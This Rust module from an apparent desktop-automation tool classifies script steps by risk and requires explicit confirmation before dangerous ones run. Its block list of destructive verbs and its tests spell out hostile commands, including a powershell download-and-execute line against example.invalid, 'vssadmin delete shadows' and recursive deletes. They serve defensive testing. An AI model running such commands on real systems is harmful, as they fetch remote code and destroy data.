//! 危险动作标记：跑之前，把"可能造成不可逆后果"的步骤摆到眼前。
//!
//! # 为什么需要它
//!
//! 台本里的 `shell` 会**真的执行程序**，`click` 会**真的点下去**。
//! 一份别人写的 `.taiben.json`，直接 `run` 等于把控制权交出去——
//! 而"删除文件""结束进程""点在不可预知的位置"这类后果，**没有撤销**。
//!
//! 这个模块不阻止任何事，只做两件事：
//! 1. 在跑之前把风险分批列出来（`Warn` / `Dangerous`）
//! 2. 有 `Dangerous` 步骤时，要求显式 `--yes` 才继续
//!
//! # 分级
//!
//! | 级别 | 含义 | 例子 |
//! |---|---|---|
//! | `Safe` | 可撤销、可重来 | 移动、聚焦、睡眠、输入文本 |
//! | `Warn` | 会改变外部状态，但通常可恢复 | 运行程序、写文件、覆盖剪贴板、关闭窗口 |
//! | `Dangerous` | 可能造成不可逆后果 | 删除/移动/格式化/结束进程/关机、点在光标当前位置 |

use crate::flow::{Action, Expect, Flow, Pre, Step};

/// 风险级别。`Ord` 用于取最大值。
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Risk {
    Safe,
    Warn,
    Dangerous,
}

impl Risk {
    pub fn label(self) -> &'static str {
        match self {
            Risk::Safe => "安全",
            Risk::Warn => "注意",
            Risk::Dangerous => "危险",
        }
    }
}

/// 一条风险记录。
#[derive(Debug, Clone)]
pub struct Finding {
    /// 第几步（1 起算）
    pub step: usize,
    pub risk: Risk,
    /// 这一步在做什么（`note` 或动作摘要）
    pub what: String,
    /// 为什么有这个风险
    pub why: String,
}

/// 扫一份（已展开的）流程，返回所有 `Warn` 及以上。
pub fn scan(flow: &Flow) -> Vec<Finding> {
    let mut out = Vec::new();
    for (i, step) in flow.steps.iter().enumerate() {
        let (a_risk, a_why) = classify_action(&step.action);
        let (e_risk, e_why) = classify_expect(&step.expect);
        // `pre.until` 里的 shell 期望同样会**真的执行程序**，而且是在"等"的名义下。
        let (p_risk, p_why) = classify_pre(&step.pre);

        let mut risk = a_risk;
        let mut why = a_why;
        if e_risk > risk {
            risk = e_risk;
            why = format!("验证阶段：{e_why}");
        }
        if p_risk > risk {
            risk = p_risk;
            why = format!("等待阶段：{p_why}");
        }
        if risk != Risk::Safe {
            out.push(Finding {
                step: i + 1,
                risk,
                what: describe_step(step),
                why,
            });
        }
    }
    out
}

fn describe_step(step: &Step) -> String {
    if !step.note.trim().is_empty() {
        return step.note.clone();
    }
    crate::explain::describe_action(&step.action)
}

/// 分类一个动作。
pub fn classify_action(action: &Action) -> (Risk, String) {
    match action {
        Action::Shell { program, args, .. } => classify_command(program, args),

        // 点在"当前位置"：那里是什么完全由屏幕决定，而且点击本身不可撤销。
        Action::Click { x: None, y: None, .. } => (
            Risk::Dangerous,
            "点击光标**当前所在处**：点到什么由当前屏幕决定，无法预判".to_string(),
        ),
        Action::Click { x: Some(_), y: Some(_), .. } => (
            Risk::Warn,
            "会点击指定坐标；那里是什么由窗口决定".to_string(),
        ),
        Action::Click { .. } => (Risk::Dangerous, "x/y 只给了一个：无法确定点在哪".to_string()),

        Action::Keys { keys } => classify_keys(keys),

        Action::Clipboard { .. } => (
            Risk::Warn,
            "会覆盖剪贴板：原来的内容不会保存".to_string(),
        ),

        // `text` 自己只是打字。但它的 `submit` 会按键——**如果焦点在控制台，
        // 等于执行刚才输入的那条命令**。所以有 submit 就至少要提醒。
        Action::Text { submit, .. } => {
            let (k_risk, k_why) = classify_keys(submit);
            if k_risk != Risk::Safe {
                return (k_risk, k_why);
            }
            if submit.trim().is_empty() {
                (Risk::Safe, String::new())
            } else {
                (
                    Risk::Warn,
                    format!("输入后会按「{submit}」；如果焦点在控制台，等于执行输入的内容"),
                )
            }
        }

        Action::Move { .. }
        | Action::Scroll { .. }
        | Action::Sleep { .. }
        | Action::Focus { .. }
        | Action::Use { .. } => (Risk::Safe, String::new()),
    }
}

/// 分类前置条件。只有 `until` 能藏动作——它的期望可能是 `shell`。
fn classify_pre(pre: &Pre) -> (Risk, String) {
    match pre {
        Pre::Until { expect, .. } => classify_expect(expect),
        _ => (Risk::Safe, String::new()),
    }
}
fn classify_expect(expect: &Expect) -> (Risk, String) {
    match expect {
        Expect::Shell { program, args, .. } => classify_command(program, args),
        _ => (Risk::Safe, String::new()),
    }
}

fn classify_keys(keys: &str) -> (Risk, String) {
    let k = keys.to_lowercase().replace(' ', "");
    // 这些组合会关窗/切窗：未保存的内容可能丢失
    let risky = ["alt+f4", "ctrl+w", "ctrl+shift+w", "ctrl+f4", "win+d", "win+l"];
    if risky.iter().any(|c| k == *c) {
        return (Risk::Warn, format!("「{keys}」可能关闭或切换窗口，未保存的内容会丢"));
    }
    (Risk::Safe, String::new())
}

/// 只读命令白名单。**默认拒绝，命中白名单才放行。**
///
/// 为什么反过来：`shell` 本质是**任意代码执行**。靠"危险词表"只能识别看起来像删除的，
/// 而 `powershell -c "iwr http://x -o y; .\y"` 一个危险词都没有——
/// 那种判法会给出**虚假的安全感**。所以默认全拦，只给明确的只读命令开口子。
const READ_ONLY: &[&str] = &[
    "type", "dir", "ver", "vol", "where", "find", "findstr", "ping", "tasklist", "whoami",
    "hostname", "netstat", "ipconfig", "echo", "set", "date", "time", "systeminfo",
];

/// 解释器：要跳过 `/c`、`-c`、`-command` 之类的开关，才能看到真正的动词。
const INTERPRETERS: &[&str] = &[
    "cmd", "powershell", "pwsh", "sh", "bash",
];

/// 破坏性动词：只用于**把理由说清楚**，不用于放行判断。
const DESTRUCTIVE: &[&str] = &[
    "del", "erase", "rd", "rmdir", "deltree", "format", "taskkill", "shutdown", "diskpart",
    "cipher", "takeown", "icacls", "remove-item", "ri", "rm", "mv", "rename", "ren",
    "clear-content", "clear-recyclebin", "move-item", "stop-process", "stop-service",
    "move", "delete", "vssadmin", "robocopy", "bcdedit", "wmic",
];

/// 分类一条命令行。
///
/// 判据：**不是"看起来像不像删除"，而是"能不能确定它只读"**。
/// 能确定 → 安全；确定不了 → 危险（要 `--yes`）。
fn classify_command(program: &str, args: &[String]) -> (Risk, String) {
    let raw = format!("{program} {}", args.join(" ")).trim().to_string();
    let lower = raw.to_lowercase();

    // 有 shell 元字符就不再算只读：> 写文件、| 管道、& 串联、; 分隔、^ 转义
    const META: &[char] = &['>', '<', '|', '&', ';', '^'];
    let has_meta = raw.chars().any(|c| META.contains(&c));

    let verb = command_verb(program, args);

    // 1) 白名单 + 无元字符 → 安全
    if !has_meta {
        if let Some(v) = &verb {
            if READ_ONLY.contains(&v.as_str()) {
                return (Risk::Safe, String::new());
            }
        }
    }

    // 2) 其余一律危险，但把理由说具体
    if let Some(v) = &verb {
        if DESTRUCTIVE.contains(&v.as_str()) {
            return (Risk::Dangerous, format!("命令里出现删除/移动/结束进程一类的词：{raw}"));
        }
    }
    if lower.contains("reg delete") || lower.contains("sc delete") {
        return (Risk::Dangerous, format!("会删除注册表项或服务：{raw}"));
    }
    if lower.contains('>') {
        return (Risk::Dangerous, format!("会写文件（目标已存在时内容被覆盖）：{raw}"));
    }
    (
        Risk::Dangerous,
        format!("会执行程序，而它做什么无法从命令行判断：{raw}"),
    )
}

/// 找出真正的动词。解释器要跳过开关；拿不准时返回 `None`（→ 危险）。
fn command_verb(program: &str, args: &[String]) -> Option<String> {
    let base = program
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(program)
        .to_lowercase();
    let base = base.strip_suffix(".exe").unwrap_or(&base).to_string();

    if INTERPRETERS.contains(&base.as_str()) {
        let mut after_switch = false;
        for a in args {
            let t = a.trim();
            if t.is_empty() {
                continue;
            }
            if t.starts_with('/') || t.starts_with('-') {
                let low = t.to_lowercase();
                if matches!(
                    low.as_str(),
                    "/c" | "/k" | "-c" | "-command" | "-encodedcommand" | "-e"
                ) {
                    after_switch = true;
                }
                continue;
            }
            if after_switch {
                // 常见写法是把整条命令塞进一个参数："del /q x 2>nul & exit /b 0"
                // 取第一个词，理由才说得具体（否则只能说"会执行程序"）
                let first = t.split_whitespace().next().unwrap_or(t);
                return Some(normalize_word(first));
            }
        }
        return None;
    }
    Some(base)
}

fn normalize_word(s: &str) -> String {
    s.to_lowercase()
        .chars()
        .filter(|c| c.is_alphanumeric() || *c == '-')
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn shell(program: &str, args: &[&str]) -> Action {
        Action::Shell {
            program: program.into(),
            args: args.iter().map(|s| s.to_string()).collect(),
            wait: None,
            timeout_ms: None,
            expect_exit_code: None,
            cwd: None,
        }
    }

    #[test]
    fn delete_is_dangerous() {
        let (r, why) = classify_action(&shell("cmd.exe", &["/c", "del", "/q", "x.txt"]));
        assert_eq!(r, Risk::Dangerous, "{why}");
    }

    #[test]
    fn readonly_commands_are_safe() {
        for args in [vec!["/c", "echo", "hi"], vec!["/c", "type", "x.txt"], vec!["/c", "ping", "-n", "1", "127.0.0.1"]] {
            let a = shell("cmd.exe", &args.iter().map(|s| *s).collect::<Vec<_>>());
            let (risk, why) = classify_action(&a);
            assert_eq!(risk, Risk::Safe, "{args:?} 应安全，实际 {why}");
        }
    }

    #[test]
    fn redirect_is_dangerous() {
        // "写文件、可能覆盖" 是不可逆的：旧内容没有撤销
        let (r, why) = classify_action(&shell("cmd.exe", &["/c", "echo", "hi>a.txt"]));
        assert_eq!(r, Risk::Dangerous, "{why}");
    }

    #[test]
    fn download_and_execute_is_dangerous() {
        // 一个"危险词"都没有，但它是在下载并运行程序
        let (r, why) = classify_action(&shell(
            "powershell",
            &["-c", "iwr http://example.invalid/x.exe -outfile x.exe; .\\x.exe"],
        ));
        assert_eq!(r, Risk::Dangerous, "{why}");
    }

    #[test]
    fn unknown_program_is_dangerous() {
        let (r, why) = classify_action(&shell("my-tool.exe", &["cleanup"]));
        assert_eq!(r, Risk::Dangerous, "{why}");
    }

    #[test]
    fn text_with_submit_is_warn() {
        // 往控制台里打字并回车 = 执行输入的内容
        let a = Action::Text { text: "del /q /s C:\\x".into(), submit: "Enter".into() };
        assert_eq!(classify_action(&a).0, Risk::Warn);
    }

    #[test]
    fn text_without_submit_is_safe() {
        let a = Action::Text { text: "hello".into(), submit: String::new() };
        assert_eq!(classify_action(&a).0, Risk::Safe);
    }

    #[test]
    fn powershell_remove_item_is_dangerous() {
        let (r, _) = classify_action(&shell("powershell", &["-c", "Remove-Item", "x"]));
        assert_eq!(r, Risk::Dangerous);
    }

    #[test]
    fn click_without_coordinates_is_dangerous() {
        let a = Action::Click { x: None, y: None, button: crate::flow::MouseButton::Left, count: 1 };
        assert_eq!(classify_action(&a).0, Risk::Dangerous);
    }

    #[test]
    fn click_with_coordinates_is_warn() {
        let a = Action::Click { x: Some(1), y: Some(2), button: crate::flow::MouseButton::Left, count: 1 };
        assert_eq!(classify_action(&a).0, Risk::Warn);
    }

    #[test]
    fn text_and_move_are_safe() {
        assert_eq!(
            classify_action(&Action::Text { text: "hi".into(), submit: String::new() }).0,
            Risk::Safe
        );
        assert_eq!(classify_action(&Action::Move { x: 1, y: 2 }).0, Risk::Safe);
    }

    #[test]
    fn clipboard_is_warn() {
        assert_eq!(classify_action(&Action::Clipboard { text: "x".into() }).0, Risk::Warn);
    }

    #[test]
    fn alt_f4_is_warn() {
        assert_eq!(classify_action(&Action::Keys { keys: "Alt+F4".into() }).0, Risk::Warn);
    }

    #[test]
    fn expect_shell_is_classified_too() {
        let e = Expect::Shell {
            program: "cmd.exe".into(),
            args: vec!["/c".into(), "del".into(), "x".into()],
            exit_code: None,
            stdout_contains: None,
            stdout_equals: None,
            timeout_ms: None,
            cwd: None,
        };
        assert_eq!(classify_expect(&e).0, Risk::Dangerous);
    }

    // ── 下面这些是"第二次审自己"时补的：它们都能绕过原来的闸门 ──

    #[test]
    fn until_shell_is_dangerous() {
        let pre = Pre::Until {
            expect: Expect::Shell {
                program: "cmd.exe".into(),
                args: vec!["/c".into(), "del".into(), "x".into()],
                exit_code: None,
                stdout_contains: None,
                stdout_equals: None,
                timeout_ms: None,
                cwd: None,
            },
            timeout_ms: None,
            interval_ms: None,
        };
        assert_eq!(classify_pre(&pre).0, Risk::Dangerous);
    }

    #[test]
    fn text_submit_alt_f4_is_warn() {
        let a = Action::Text { text: "x".into(), submit: "Alt+F4".into() };
        assert_eq!(classify_action(&a).0, Risk::Warn);
    }

    #[test]
    fn windows_move_is_dangerous() {
        assert_eq!(
            classify_action(&shell("cmd.exe", &["/c", "move", "a.txt", "b.txt"])).0,
            Risk::Dangerous
        );
    }

    #[test]
    fn vssadmin_delete_is_dangerous() {
        assert_eq!(
            classify_action(&shell("cmd.exe", &["/c", "vssadmin", "delete", "shadows"])).0,
            Risk::Dangerous
        );
    }

    #[test]
    fn copy_is_dangerous() {
        // copy 会覆盖同名目标：旧内容不可恢复
        assert_eq!(
            classify_action(&shell("cmd.exe", &["/c", "copy", "a.txt", "b.txt"])).0,
            Risk::Dangerous
        );
    }
}
